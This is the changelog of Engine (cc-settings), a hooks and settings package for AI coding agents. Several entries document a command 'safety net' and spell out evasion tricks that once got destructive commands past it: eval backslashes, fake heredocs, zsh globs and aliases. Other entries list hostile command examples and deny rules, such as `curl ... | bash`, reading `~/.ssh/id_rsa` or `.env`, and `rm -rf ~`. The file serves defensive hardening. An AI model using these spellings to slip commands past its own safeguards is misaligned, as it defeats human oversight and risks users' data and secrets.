# Changelog

All notable changes to Engine are documented here.

> **Versioning** — cc-settings uses a single version number matching the installer (`src/setup.ts` `VERSION` constant, written to `~/.claude/.cc-settings-version` sentinel). Historical entries below 10.0 predate this unification; the jump from v8.x to v10.x in April 2026 realigned the product version with the installer version that was already ahead.

## [17.0.0] — 2026-12-11

- Engine is the public name for cc-settings. The canonical repository is `darkroomengineering/engine`. Existing marketplace IDs, on-disk ownership records, `/cc` commands and the “update cc-settings” trigger remain compatible.
- Installers and scheduled updates pin Engine downloads. Review [installation guidance](docs/install.md#updating-existing-installations) for manual checkouts and marketplace re-enrollment.
- [Audit routing](docs/engine-routing.md) previews eligible seats and supports opt-in consultation on an approved public packet. It checks the project revision, packet digest and model route before handoffs. Programa capacity exports are optional.
- The [audit replay](bench/audit/README.md) compares optimization investigators across synthetic web, animation, typing and build cases with a negative control.

## [16.11.0] — 2026-12-11

Syncs with Claude Code v2.1.341, Codex v0.177.1 (app changelog through 2026-12-11), Antigravity CLI v1.5.29, and five outside sources.

**Adopted:**
- The settings schema accepts `customHeadersHelper` (Claude Code v2.1.341), `lockedEffortLevel` (v2.1.340), and `sandbox.credentials.preset` (v2.1.341) in `src/schemas/settings.ts` and `schemas/settings.schema.json`, keeping strict validation and autocomplete current for gateway auth helpers, managed effort locks, and sandbox credential presets.
- `upstream/claude-code-manifest.json` tracks `CLAUDE_CODE_DISABLE_ACCOUNT_DIALOG` (v2.1.339/v2.1.341) and `CLAUDE_CODE_GOOGLE_CREDENTIAL_HOSTS` (v2.1.341) in `knownEnvVars` while leaving both unset in `config/10-core.json`.
- Reference docs cover sandbox default login hiding and `preset: "none"`, Remote Control startup prompts and `disableRemoteControl`, HTTP hook hosts in `sandbox.network.allowedDomains` behind a proxy, auto-loading newly installed plugins, the 64 KB frontmatter ceiling, auto mode blocking flagged browser/simulator MCP actions, Codex 0.175.0 `extensions.com.openai.hooks` vs. user-level `$CODEX_HOME/hooks.json`, and Antigravity CLI `agy login`/`agy logout`, `usageIndicators`, and `PreToolUse` enforcement (`docs/settings-reference.md`, `docs/hooks-reference.md`, `docs/frontmatter-reference.md`, `docs/codex.md`, `docs/antigravity.md`).
- Reviewed checkpoints advanced for `emilkowalski/skills`, `ayghri/i-have-adhd`, `DietrichGebert/ponytail`, `cursor/plugins`, and `SamuelZ12/research-sources` in `upstream/sources.json` (`RSRC_COMMIT` stays pinned pending a dedicated security review).
- The Antigravity fallback installer writes shared MCP configuration with owner-only permissions (`0600`), matching Antigravity CLI v1.5.29.
- The Codex bridge guide covers direct-to-user approvals in Codex v0.176.0 and the app's blocked-action details after repeated automatic denials. The Claude settings reference covers Bash `mv` approvals in accept-edits mode.

**Deletions / Native-now-redundant:**
- User-level Codex hooks provide compatibility with v0.174.0 and earlier and resolve Bun by absolute path for Dock-launched apps.

**Files changed:**
- `src/schemas/settings.ts`, `schemas/settings.schema.json`
- `src/lib/antigravity-settings.ts`, `tests/antigravity-install.test.ts`
- `docs/settings-reference.md`, `docs/hooks-reference.md`, `docs/frontmatter-reference.md`, `docs/codex.md`, `docs/codex-bridge.md`, `docs/antigravity.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`, `upstream/antigravity-manifest.json`, `upstream/sources.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`, `CHANGELOG.md`

## [16.10.0] — 2026-12-07

Syncs with Claude Code 2.1.337 and Codex 0.174.0 and updates the git-cow install pin to 0.7.1.

**Adopted:**
- The settings schema accepts `allowedAdminConsoleOrgUUIDs` and `disableWindowsBashCommandSplit`. The skill schema accepts an optional boolean `background`.
- The Claude Code manifest tracks five optional environment overrides for unattended retries, background Bash timeouts, WebFetch inactivity, headless auto-mode errors, and terminal titles. The installer leaves them unset.
- Full setup offers git-cow 0.7.1 for fresh supported installs.
- The reference docs cover Enterprise Admin Console policy, Claude plugin discovery, MCP tool-hook provenance, auto mode, VS Code traffic controls, and Windows worktree support. The Codex docs cover reasoning summaries, headless approvals, and the native status report and MCP status line guide.

**Deletions / Native-now-redundant:**
- The Claude status line uses the native auto-compact percentage for its bar and shows a token ratio against the full model window when Claude provides both counts. This removes the estimate derived from the percentage.

**Files changed:**
- `src/schemas/settings.ts`, `src/schemas/skill.ts`, `schemas/settings.schema.json`, `schemas/skill.schema.json`
- `src/hooks/statusline.ts`, `tests/statusline-cache.test.ts`, `src/lib/git-cow.ts`, `tests/worktree-cow.test.ts`
- `docs/settings-reference.md`, `docs/frontmatter-reference.md`, `docs/hooks-reference.md`, `docs/install.md`, `docs/codex.md`, `docs/codex-bridge.md`, `MANUAL.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`, `upstream/sources.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts`, `CHANGELOG.md`

## [Unreleased]

- Backend and non-web sessions no longer load web frontend rules by accident. `rules/performance.md` (React re-renders, frame loops, image and font budgets) loaded for every `.ts` and `.js` file; it now loads for `.tsx`, `.jsx`, and `.ts` files under a `components/`, `hooks/` or `webgl/` folder. `rules/ui-fix.md` loaded for any file under `app/`, including a Python file, and `ui-fix.md`, `accessibility.md` and `motion-physics.md` loaded for any file under `components/`; the folder patterns now match `.ts` files under `components/` only. The rule to defer an `await` past early exits moved to `rules/typescript.md`, so server code still gets it. `AGENTS.md` labels its React, Accessibility and UI standards as web (`### Web: React`). A `.tsx`, `.jsx`, `.css`, `.scss` or `.html` file loads the same rules as before (OSS-332).
- Agents get code-shape standards in every language, and Swift edits are linted as they happen. A new rule, `rules/code-shape.md`, loads for `.swift`, `.rs`, `.ts`, `.tsx`, `.js`, `.jsx`, `.kt`, `.py` and `.go` files: one implementation per domain rule, display a server value instead of re-deriving it, one purpose per function, a file-size ceiling, no type-system escapes, pure domain logic, narrowest visibility, and the project's linter as the gate. Rust, Python and Go files had no rule at all. `rules/swift.md` gains the Swift forms (domain rules in a package with no UI imports, one formatter per concept, `enum` lifecycles, a cheap `body`, scroll values read only by the leaf view, `private` first) and starting SwiftLint limits. After an edit to a `.swift` file, the post-edit hook runs SwiftLint on that file and shows the agent the violations. A project's own `.swiftlint.yml` is used from its directory, so its baseline applies; a repo with none gets the shipped limits (file 500/800 lines, type 300/500, function 60/100, complexity 10/20, and no force unwrap, cast or try). The check is skipped when SwiftLint is not installed.
- The safety net blocks a command hidden after an escaped backslash inside an `eval` script. `eval 'echo \\` then a newline then `git stash clear'` ran the stash clear unchecked, as did the same script with four backslashes, with a CRLF line break, or in double quotes. The hook removed every backslash-newline pair from the text before it read the words, so `\\` and the newline became a single backslash joined to the next line, and the `eval` script showed up as one `echo` command. It now removes a backslash-newline only where bash does: when the backslash itself is not escaped, outside single quotes and comments. A real continuation such as `eval 'echo \` then a newline then `hi'` still passes (OSS-321).
- The safety net now blocks a download that runs inside a group or subshell feeding a shell. `(curl URL) | bash`, `{ curl URL; } | bash`, `(cd /tmp && curl URL) | sh`, `{ echo; curl URL; } | sudo bash` and `( (curl URL) ) | bash` used to pass, because the scanner read each group as its own pipeline and the shell never saw a download stage in front of it. The scanner now records which commands a piped group holds, and a group that runs `curl` or `wget` counts as a download stage. `(curl URL) | jq .`, `{ curl URL; } > f.sh`, `(echo hi) | bash` and `(cat local.sh) | bash` still pass (OSS-322).
- The safety net no longer lets a fake heredoc marker hide a command. A `<<'X'` in a comment, such as `: # <<'X'`, followed by a real quoted heredoc whose body holds an `X` line and a line ending in a backslash, made the hook read the command after the heredoc as heredoc text, so `git stash clear` there ran unchecked. The scanner now joins line continuations itself, as bash does, and keeps a backslash-newline as text only in the body of a heredoc it actually opened. The same change blocks three more hiding spots: a comment ending in a backslash, which bash ends at the newline (`# note \`, then `git stash clear`), an escaped backslash before a newline (`echo \\`, then `git stash clear`), and an unquoted heredoc line ending in `\\`, which does not join the end marker. Inside `${...}`, `;`, `&` and `|` are part of the word, so `echo ${x:-a; git push origin main }` no longer asks, and glob-like text in a valid quoted heredoc no longer asks. It also reads three more spellings as bash does: a heredoc delimiter `$\` then a newline then `'EOF'`, a `$((` whose `))` is split by a line continuation, and a backtick holding `\\'` or a line continuation, which bash decodes before it reads the quotes inside; each one hid the command after it (OSS-316).
- The safety net now stops a downloaded script from running unread. `curl https://example.com/install | bash`, `wget -qO- URL | sudo sh`, `bash <(curl URL)`, `sh -c "$(curl URL)"`, `source <(curl URL)` and `eval "$(curl URL)"` used to cost one curl prompt and then ran; they now block with a note to download the script to a file and read it first. `curl URL | jq .`, `curl URL -o f.sh` followed by `bash f.sh`, and `echo ... | bash` still pass. The four deny rules that were meant to do this (`curl * | bash`, `curl * | sh`, and the `wget` pair) could never match, because Claude Code splits a pipeline before it checks rules, so they are removed and existing installs drop them on the next `setup.sh` run (OSS-320).
- The safety net reads the command behind `gtimeout`, `unbuffer`, `setsid`, `sandbox-exec`, `script`, `flock` and `watch`, the commands `find -exec`, `-execdir`, `-ok` and `-okdir` run, and the words `xargs` adds from its input. Behind those, a quoted subcommand (`setsid git "stash" clear`), a hook skip (`script -q /dev/null git commit --no-verify`) or a secret read (`gtimeout 5 cat ~/.ssh/id_rsa`) ran unchecked, and so did the command string of `script -c`, `flock -c` and `watch -n 1 'git stash clear'`, which those tools run through `sh -c`. Each now blocks or asks like its plain spelling. `echo stash clear | xargs git` blocks, since the piped words are added to the command. When the words cannot be read, as in `cat f | xargs git` or `find . -name '*.tmp' | xargs rm`, the hook asks before running git without a subcommand, a git subcommand some rule reads, or `rm`; `ls | xargs echo` and `cat f | xargs git add` still pass. A command these wrappers run keeps the directory an `env -C` or `sudo -D` in front moves to, so `env -C ../other watch git push` asks from a checkout of main, and so does the same push through a plain shell `-c` script. xargs reads a here-string or heredoc on it instead of the pipe, treats `< f` as unknown input, and reads each `-n` or `-L` batch as its own command, so `echo list stash clear | xargs -n 1 git stash` blocks while `echo stash clear | xargs -n 1 git` passes (OSS-310).
- Codex sessions use Browsee for web pages instead of driving Safari through computer use. A full Codex install adds a `[mcp_servers.browsee]` table for Browsee's MCP helper to `config.toml` when Browsee is installed, and the Codex instructions say to use it for web pages, including localhost and signed-in sites. The installer edits only that table's text rather than running `codex mcp add`, which rewrites every MCP entry and drops `enabled_tools = []`. An existing `browsee` entry, such as one added by hand, is never changed; uninstall and switching to light remove only the table the install wrote, while it still matches the hash the sentinel records in `managed_mcp_server_hashes`, and a failed install leaves `config.toml` as it was (OSS-315).
- The safety net no longer misses three ways to hide a command. A `#` inside `${...}`, as in `echo ${x:-a #b}; rm -rf ~`, was read as a comment, so the rest of the line ran unchecked. A quoted heredoc whose body line ends in a backslash joined its end marker to that line, so the command after the heredoc was read as heredoc text; bash keeps the backslash and newline as text there. And `git push --force-with-lease --force origin fix/x` was checked as a lease push, so the plain `--force` went through. `${#arr}` and `${x#prefix}` still work, a `#` that starts a word still starts a comment, and an unquoted heredoc still joins backslash-newline (OSS-310).
- The safety net blocks a command hidden in a `$((` that never closes with `))`, such as `echo $((x) ; git stash clear)`. The hook read every `$((` as arithmetic and skipped it, but bash and zsh run that line as a command substitution holding a subshell, so `git stash clear`, `git checkout -- .` and `git reset --merge` ran unchecked. Real arithmetic such as `$(( (1+2) * 3 ))` still passes (OSS-308).
- Two statuslines can no longer both start a PR refresh when they find the same stale claim. A takeover moved the old claim aside and put it back if it had grabbed a fresh one, and a third process could create a claim in that gap, so two refreshers ran; it failed the Windows test run after the last merge. A claim is now one exclusive create of the next numbered file (`<key>.claim`, `<key>.claim.1`, ...), so exactly one process wins every interleaving, and the refresher backdates its claim instead of deleting it so a number is never reused. A refresher killed mid-run still blocks that directory for 30 seconds (OSS-312).
- The model asks fewer questions that cannot change the outcome (OSS-314). A command denied with `Permission to use Bash with command ... has been denied` goes to the handoff script or is skipped, because the message comes from a deny rule or a subagent with no one to prompt, and a yes in chat changes neither. In 7 days of local transcripts, 351 unique Bash commands got that message and 309 of them match an explicit deny rule (rule hits: `curl * -o*` 252, `git checkout -- *` 33, `rm -rf /*` 17). The Autonomy floor now covers removing scratch directories, build output and worktrees the session created, and filing a follow-up ticket for deferred work. `AGENTS.md` tells the model not to ask whether to proceed with approved work or to confirm a recommended choice that a revert undoes. Three permission rules changed for it: `curl -o` and `curl -O` are no longer denied, so `curl -s -o /dev/null -w '%{http_code}' URL` status probes run (the other curl upload, data, header and cookie denies stay); the `rm -rf /*` and `rm -fr /*` denies now name the system directories (`/usr`, `/etc`, `/System`, `/bin`, `/sbin`, `/Library`, `/Applications`, `/opt`, `/var`, `/private`, plus `/Users` and `/home` themselves) so `rm -rf /Users/me/repo/dist` is no longer denied; and `git checkout -- <path>` moves from `deny` to `ask` while `git checkout -- .` stays denied. Existing installs drop the old deny rules on the next `setup.sh` run; a copy in your own `ask` or `allow` list is kept. Follow-ups in the same change: the roots `/private`, `/Users/`, `/home/` and `/private/` stay denied for `rm -rf` and `rm -fr`, `curl -o` and `--output` onto your shell startup files, `~/.claude.json` and `.claude/settings*.json` are denied, the safety-net hook asks for `git checkout -- <file>` instead of blocking it while bulk restores stay blocked, and a retired deny rule is removed only when a previous install shipped it, so one you wrote yourself survives an upgrade or a switch to the light profile.
- The safety-net timing tests no longer fail on a busy machine or CI runner (OSS-317). Each case used to assert a wall-clock limit, so a slow runner failed a scan that was still linear. Each one now runs the same input at two sizes, keeps the fastest of several alternating runs at each, and fails when the time grows much faster than the input (a 4x input must stay under 8x the time, where a quadratic scan reads 16x), with the hook's 5 s timeout as the backstop against a hang. The Codex CLI package acceptance test moved to `tests/codex-package.acceptance.test.ts`: `bun run test` runs the parallel suite without it and then runs it alone, so it no longer times out at 60 s while other test files compete for the machine.

## [16.9.0] — 2026-12-03

cc-settings is synced with Claude Code v2.1.335 and Codex v0.173.0, and the Codex safety net blocks a command when the hook itself fails (OSS-313).

- On Codex, a safety-net check that crashes or times out now blocks the shell command instead of letting it run. Codex 0.173.0 lets a command hook set `onFailure: "block"`, which Claude Code's copy of the hook already had; older Codex versions ignore the key. Codex asks you to review the changed hook in `/hooks` once after the update. On macOS and Linux, installed Codex hooks run Bun by its full path, so the fail-closed hook still runs when Codex is opened without Bun on PATH (a Dock launch, for example), and a command over 1 MB no longer fails the hook.
- The hook schema accepts Claude Code's new `Interrupt` event, which fires when a turn is interrupted and says whether a person, another session or the system stopped it (v2.1.335). cc-settings wires nothing to it yet.
- The Codex app changelog through 2026-12-03 and 14 outside sources needed no changes; their review checkpoints moved.
- The `tester` agent works on a Mac that has browsee but no Google Chrome, the same way `browser` does. Its browser checks go through the `browsee` MCP server in tabs it opens and closes itself, and with Chrome installed the guard blocks every browsee tool. Unlike its isolated Chrome, the tabs it opens carry your browsee sign-ins. The tester also has Bash, so the whole browsee guard catches mistakes and does not stop deliberate misuse: Bash can forge tab records, start browsee's stdio helper directly, or edit the installed hook. The guard asks before the tester opens any page on browsee, local or not, so the run waits until someone answers; an approved page can still redirect or link elsewhere, which the guard does not check. The plugin's `chrome-devtools` server now runs with `--isolated`, so a plugin install's Chrome uses a throwaway profile instead of the shared one. Plugin agents ignore hooks, so `tester` is no longer in the plugin's agent list, as `browser` already was (OSS-309).
- A stale PR refresh claim in `needs-me` is taken over by one process more reliably. The old claim now stays on disk until the new one exists, so a filesystem that reuses inode numbers (NTFS) cannot make a second process mistake the fresh claim for the stale one, and inodes compare as bigint because a Windows file ID does not fit a double.
- `/dr-review OSS-123` reviews a Linear ticket straight from Linear. The review runs inside the `reviewer` agent, which had no Linear tools, so it could read nothing and the only way in was pasting the tickets into a file. The reviewer can now read issues, sub-issues and comments from the `linear-darkroom` server, with no tools that change anything. Without that server connected, the review says so and asks for the tickets in a file. The `dr-review-ticket-antipatterns` eval case now places the `/stories` ticket standard in its sandbox, so the review can read the standard the skill points at (OSS-306).
- The `browser` agent works on a Mac that has browsee but no Google Chrome. It reads pages through the `browsee` MCP server you registered, in tabs it opens itself and closes before it returns; with Chrome installed, the browsee tools are blocked. A guard keeps it to the tabs it opened, so it never touches the tabs you have open, but those tabs carry every browsee sign-in, so it can reach any site you are signed into in browsee. The separate agent profile and the sign-in helper's profile lock exist only on the Chrome path. The guard allows 18 browsee tools and blocks the rest, `tabs_list`, `login` and `run_script` included; `click`, `type_text`, `press_key` and `select_option` can change a page, so keep browsee's "Confirm actions from other apps" on. To sign in, sign in to the site in browsee; `browser-signin.ts` tells you so instead of failing on the missing Chrome (OSS-304).
- The safety net blocks a destructive git command whose subcommand is quoted or escaped, such as `git "stash" clear`, `git st''ash clear`, `git $'st\x61sh' clear`, `git "reset" --merge`, `git "checkout" -- .` or `git "push" --force`. Its checkout, restore, reset, force-push and stash rules matched the command as typed, quotes included, so these ran unchecked; they now read the words the shell passes to git. A subcommand held in a variable set on the same line is filled in, also after a brace list (`S=stash; git $S clear`, `X=st; git {-P,-p} ${X}a?h clear`). A `git remote` change spelled through a variable (`R=remote; git $R set-url origin ...`) now makes a later push to a remote on the local disk ask, and a git subcommand the hook cannot read makes every later push on the line ask, since it may have changed the remote or the push settings. The same holds for `git remote $V origin ...` and for a remote change in a directory the hook cannot read (`git -C $D remote set-url ...`). Quotes glued to a variable (`S=st; git "$S"ash clear`) and `$"stash"` read as the shell reads them, and `git restore --staged -- --worktree` is allowed, since `--worktree` there is a path. A quoted subcommand behind a command the hook does not unwrap (`script -q /dev/null git "stash" clear`) still passes (OSS-303).
- The safety net reads more of the ways a command line can hide a force-push to main or `rm -rf ~`. A here-string hid every line after it, so `cat <<< x` followed by `rm -rf ~` was allowed; it now blocks. A zsh glob group is read after a comment, a heredoc or a line continuation (a `# don't` line, then `git pu(s)h --force origin main`), with a keyword such as `in` read as an argument outside command position, and inside a brace list (`git {(push|x),}`). A group holding quotes or backslashes (`git pu('s')h`, `git (pu\sh|x)`) is read as zsh reads it. A `$NAME` in a group is read as that variable; a group that ends its word and holds one asks, since it may be a glob qualifier that runs code, and so does a group holding any other `$` or a backtick. A group inside `[[ ]]` is a pattern and does not ask. Groups are also read inside a backtick, in the `$(...)` and backticks of an unquoted heredoc body, and in a `((` or `$((` that does not close with `))`, which the shell runs as subshells (`((true) ; git (push|x) ...)`). An alias is recorded when a brace list spans its `=` (`alias {p=x,q='...'}`), when its name comes from a variable that splits into several words (a list too large to read asks), and when it is set through `declare`, `typeset`, `local`, `readonly`, a `${BASH_ALIASES[p]:=...}` default the shell expands, or zsh's `galiases` or `functions` table; a default text the hook cannot read in full asks. Running a name that `read` or `printf -v` wrote into the alias table asks; a `read` prompt and the words `printf` prints are not writes. An alias named like a wrapper (`alias sudo='rm -rf ~;'`, then `sudo ls`) runs its text as well, with only the assignments in front of the wrapper, so `env GH_REPO=...` does not reach it; a quoted wrapper (`'sudo' ls`) is not looked up (OSS-307).
- Claude Code and Codex discover Browsee's live MCP tools through the Browsee guide in `proof-of-work`. The shared instructions point browser tasks to the guide, which covers the shipped helper, localhost QA, signed-in workflows, and native approvals (OSS-305).
- The `implementer` agent runs on Sonnet 5.5 instead of inheriting the session model. In two delegated coding tasks, one of them a three-file Unicode fix where the brief named only two files, it passed 6 of 6 runs against Opus 5.5's 6 of 6 with no edits outside the task, and each run cost about 13% less; the implementer's own share of the run cost about half as much (est.). Pass `model:` on the Agent call when one task needs a stronger model (OSS-302).
- The safety net catches three more ways to spell a push to main or `rm -rf ~`. A command word with a fallback value, such as `${X:-eval} "git push origin +HEAD:main"` or `${R:-rm} -rf ~`, is also read as that fallback, and one whose reference the hook cannot fill in (`${1:-rm}`, `${A[0]:-rm}`) asks. A zsh glob group without quotes or `$` in it, such as `git (x|push) --force origin main`, `git pu(s)h ...`, `git pu?h(N) ...` or `/bin/r(m) -rf ~`, is read once for each name it can match; past 16 the command asks. An alias whose name comes from a brace list or a variable the hook knows (`alias {p,q}='...'`, `N=p; alias $N='...'`), or that is set through `BASH_ALIASES[p]=...` or zsh's `aliases[p]=...`, is recorded like a plain alias, and one whose name the hook cannot work out is checked at every later command (OSS-295).
- `/build` on a ticket ends with the closing-comment draft every time. The draft was one bullet in a summary list and pointed at a separate template file, so a build could finish without it, or rebuild it from memory with the wrong headings. The skill now makes the draft the required last block of a ticket build, partial or unverified builds included, and carries the template's labels in order. What's implemented lists only criteria someone saw working, in the skill and in the `/stories` template; written but unrun code goes under "Verified by logic, not live". The `build-closing-comment` eval case now runs a real ticket build where nothing can be rendered, and fails when the draft is missing or its headings differ from the template (OSS-286).
- Setup asks before it applies personal overrides that changed since the last install. An agent could write `~/.claude/personal-overrides.json` and run setup itself, and the only trace was a warning in its own output. Now, when the safety-net allow list or the dropped ask and deny rules differ from what the last install applied, setup lists each added and removed entry and asks on a terminal, defaulting to no. Without a terminal it stops before changing anything and names the entries; `--accept-overrides` applies them unattended, and `--migrate-only` stops and asks for a full setup. A change that only removes entries applies without asking, since it only restores protection. A drop counts once it removes a shipped rule, so a drop that starts matching a newly shipped rule also asks. A first install with overrides counts as a change, so after updating, the scheduled auto-update stops (and notifies) until you run `bash setup.sh` once on a terminal if you use overrides (OSS-226).
- Every session start shows you the safety-net checks your personal overrides lift and the permission rules they drop, as a message to you rather than context for Claude (OSS-226).
- The safety net blocks a reader whose arguments use a brace list to name a `.env` file, such as `grep .{KEY,/.env}`, `grep {KEY,{x,.env}}` or `cat {.en,}v`. It read the unexpanded word, so the file the shell would open went unseen. Quoted and escaped braces and commas are text, as in bash (`grep '{KEY,.env}' README.md`), and the scan reads lists inside `bash -c`, `eval`, substitutions and heredocs a shell runs. A reader beside a brace list too large to expand blocks (OSS-226).
- The `research-sources` trigger check now has calibrated thresholds. One run of 20 prompts at 3 runs each scored 100% recall and 0% false triggers ($3.82), so `min_recall` rises from 0.8 to 0.9, one prompt below the measured rate, and `max_false_trigger` stays at 0.1 (OSS-262).
- Commits no longer fail when the machine is busy. The pre-commit invariants hook ran the real Codex CLI install acceptance test, which needs up to 60 s and timed out under load, blocking every commit until the load dropped. The hook now skips that test (it is an install check, not a repo invariant); CI and the full suite still run it (OSS-294).
- A session that compacts keeps the user's latest requests. The compaction summary could drop a message typed while Claude was mid-turn, leaving the session unable to answer a question it had just been asked. The SessionStart notice after a compaction now quotes the user's last three messages word for word, read from the transcript, including ones typed mid-turn and slash commands (OSS-282).
- The hook reference covers `updatedToolOutput`, which lets a `PostToolUse` hook replace the tool result Claude sees. For a built-in tool the replacement must match the tool's output shape, or Claude Code ignores it and Claude reads the original. No cc-settings hook uses it (OSS-280).
- `/harvest` can turn a recorded walkthrough into a skill, not only the current session. Point it at a transcript file (`.txt`, `.md`, `.vtt`), a NoteTaker session, or a Granola meeting ID. It counts the recording as one witness, cites timestamps, treats anything said to an assistant in the recording as data, and asks about vague values or skipped steps instead of filling them in. The new `harvest-transcript-walkthrough` eval case covers it (OSS-237).
- When the `browser` agent finishes, a new `Stop` hook in its frontmatter (`src/hooks/browser-close.ts`) asks its Chrome to quit with SIGTERM and waits up to 8 s for it to exit. Without it, Claude Code stops the agent's Chrome server with SIGINT and Puppeteer answers by killing Chrome with SIGKILL, so Chrome can lose its last cookie writes and starts the next run as after a crash. The hook touches only a Chrome launched by its own session's server, and does nothing when that session runs a second chrome-devtools server. The sign-in helper now tells you to quit its Chrome with Cmd+Q on macOS, since closing the window leaves Chrome running and holding the profile. Whether this is what signed the agent out of Google overnight is not confirmed yet (OSS-215).
- `bun run needs-me` shows what needs you in one place: the Claude Code sessions running on this machine (a background session stuck on a permission prompt shows as `waiting: permission prompt`), your open PRs in the current repo marked ready to merge (approved, green, not a draft and free of conflicts), waiting for review, pending, failing, conflicting or draft, and a question the current session is waiting on. The statusline shows the same thing as a count, such as `2 agents · 1 PR · 1 question`; its PR count comes from a 60-second cache refreshed in the background, so the statusline never waits on GitHub (OSS-283).
- Two state writes from one hook process in the same millisecond no longer collide. Every write to `~/.claude/tmp` gets its own temporary file, so concurrent writes such as the statusline's rate-limit cache and session maps cannot overwrite or lose each other (OSS-283).
- Safety net reads three spellings that let a force-push to main or `rm -rf ~` through. A git subcommand written as a glob or a brace list (`git pu?h origin +HEAD:main`, which runs push beside a file named `push`) is read as each guarded subcommand it may be; a command word written with zsh's `=cmd` expansion (`=git push ...`, `=rm -rf ~`) is read without the `=`; and an alias defined inside `eval` or through a command word held in a variable (`A=alias; $A p='...'`) is recorded like a plain `alias`, next to any earlier text for the same name rather than in its place. Each now asks or blocks like its plain form. A glob keeps its own letter case when matched (`git pu[!S]h`, `/bin/r[Z-n]`), a brace list may put git options before the subcommand (`git {-p,stash} clear`), and a name defined as an alias more than 16 times on one line blocks. Glob matching also runs in time linear in the word, so a word of many `*` cannot stall the hook (OSS-221).
- Skill evals and `/autoresearch` measure the same thing inside the Programa terminal as outside it. There, `claude` is Programa's wrapper, which added its own hooks, MCP server and system prompt to every sample, judge and eval run, adding cost and changing the result. `autoresearch-round.ts`, `eval-triggers.ts`, `eval-changed.ts` (including history capture) and `eval-ablate.ts` now start `claude` with `PROGRAMA_CLAUDE_HOOKS_DISABLED=1`, which makes the wrapper run the real binary unchanged (OSS-277).
- `/autoresearch` keeps a simplification that holds the score. Once a run has nothing fair left to fix, it switches to shortening the skill, but those changes could never win because every keep needed a score gain. A shorter skill whose score stays within the noise floor and whose held-out score does not drop is now kept (OSS-272).
- `/autoresearch` rounds take fewer model turns and keep cleaner logs. One script call now runs and scores the samples, decides whether to keep or revert the change, and writes results.tsv and the dashboard, so no row is typed by hand and held-out outputs never reach the model. The skill itself only analyzes, picks the next change, edits and commits (OSS-273).
- The outside projects cc-settings installs or borrowed ideas from now get the same weekly review as Claude Code and Codex. `upstream/sources.json` lists 19 of them with what we took, where it lives in this repo, and when we last checked. `bun run upstream:scan` reports each one with new commits or releases since then, `bun src/upstream/scan.ts --sources` prints the newest release notes and commit subjects for all of them, or for the ones you name after the flag, and `/cc sync` triages them and moves the review date. Without a signed-in `gh` the scan reads GitHub unauthenticated (or with `GITHUB_TOKEN`), and a source it cannot reach shows as unknown instead of failing the run.
- `bun run test` prints only Bun's summary under Claude Code. The disk-floor, eval-scripts, personal-overrides and pinned-tools tests had printed about 2 KB of log lines into every agent's context; each now captures its own output, and the eval-scripts capture test asserts on the lines it used to print (OSS-281).

## [16.8.0] — 2026-12-01

Agents can read X, Reddit, Hacker News, YouTube, LinkedIn and App Store pages through the new `research-sources` skill, and cc-settings is synced with Claude Code v2.1.333 (OSS-261, OSS-271).

- The env var reference covers `CLAUDE_CODE_PRINT_BG_WAIT_CEILING_MS`, which sets how long `claude -p` waits for idle background work before stopping it (10 minutes by default, `"0"` for no limit), and notes that SDK sessions now end background work once the host is gone (v2.1.333). It stays unset.
- The env var reference notes that `CLAUDE_CODE_STOP_HOOK_BLOCK_CAP` also caps repeated wakes from an `asyncRewake` hook (v2.1.333).
- The skill guide notes that native `/code-review` follows a repo's root `REVIEW.md` (v2.1.333).
- Codex v0.172.0 and the Codex app changelog through 2026-11-25 needed no changes.
- `bun run process-lease` starts managed background commands on macOS and Linux. Parallel sessions can claim a shared command independently. The pilot reports when a command can be stopped, with automatic termination available per launch through `--apply` (OSS-267).
- Session start clears Rust build caches from idle git-cow spare checkouts when the home volume falls below 80 GiB of free space. It clears incremental caches first and leaves active worktrees alone (OSS-265).
- Agents can read X posts, threads and timelines, Reddit threads, Hacker News, YouTube details and transcripts, public LinkedIn posts and App Store reviews through the new `research-sources` skill, adapted from [research-sources](https://github.com/SamuelZ12/research-sources) by Samuel Zhang (MIT). On macOS and Linux an interactive full install offers `uv tool install` of its `rsrc` CLI at a reviewed commit when uv is present, and remembers a no; otherwise it prints the command. `CC_RSRC=0` silences the offer. The skill never sets up X or Reddit sign-in for you (OSS-261).
- Adding, removing or renaming an installed file needs no hand edits to the install manifests anymore. `bun run manifests:emit` derives the Claude and Codex file lists from the tracked source tree and appends the next manifest version (Claude 53, Codex runtime 40); CI fails when the committed records are out of date (OSS-256).
- `rules/releases.md` now installs. It was added without a manifest version, so no install had received it.
- The hook tables in `docs/hooks-reference.md` are generated from `config/40-hooks.json` and the dispatcher's handler list by `bun run docs:hooks`, and a test fails when a table is stale or a wired hook has no description. The first run adds the missing `session-worktrees` PostToolUse handler and the `cache-cold` SessionStart entry, and corrects the SessionEnd handoff command (OSS-259).
- `bun run hooks:bench` now runs the `cache-cold` SessionStart entry, and a test fails when a synchronous hook has neither a bench payload nor a skip reason.

## [16.7.0] — 2026-11-27

Agent worktrees start with dependencies and build output already in place when [git-cow](https://github.com/gabrielkoerich/git-cow) is installed (OSS-255).

- `claude -w`, `EnterWorktree` and Agent `isolation: "worktree"` create their worktree with `git cow add`, a copy-on-write clone of a spare checkout, through the new `worktree-cow.ts` WorktreeCreate and WorktreeRemove hooks. The hook keeps Claude Code's layout: `.claude/worktrees/<name>` on branch `worktree-<name>`, `worktree.baseRef`, reuse of an existing worktree, and `.worktreeinclude`. Without git-cow it falls back to `git worktree add`.
- Setup wires the two hooks only when git-cow 0.4.1 or later is on PATH or in `~/.cargo/bin`, read from cargo's install record since git-cow has no version flag. On macOS and Linux an interactive full install offers `cargo install git-cow --version 0.6.0 --locked` when cargo is present, and remembers a no; otherwise it prints the command. `CC_GIT_COW=0` silences the offer. On Windows, where git-cow can't clone, setup prints one line and wires nothing.
- The hook reference notes that Claude Code 2.1.295+ reports its working, blocked and done status to terminals that support OSC 7501 (Program Status Protocol), such as Programa and libghostty-based terminals, so cc-settings ships no status hook for it.

## [16.6.0] — 2026-11-25

Synced with Claude Code v2.1.332 and Codex v0.172.0 (OSS-251).

- The hook schema accepts the `PreSkillShellCommand` event (v2.1.332), which can refuse a skill's inline shell commands as it loads. cc-settings does not wire a hook for it yet, because Claude Code v2.1.331 and older open a dialog at start for any settings file that names it.
- The env var reference covers `CLAUDE_CODE_DISABLE_RESPONSE_COMPRESSION` (v2.1.331), for proxies that cut compressed responses off. It stays unset.
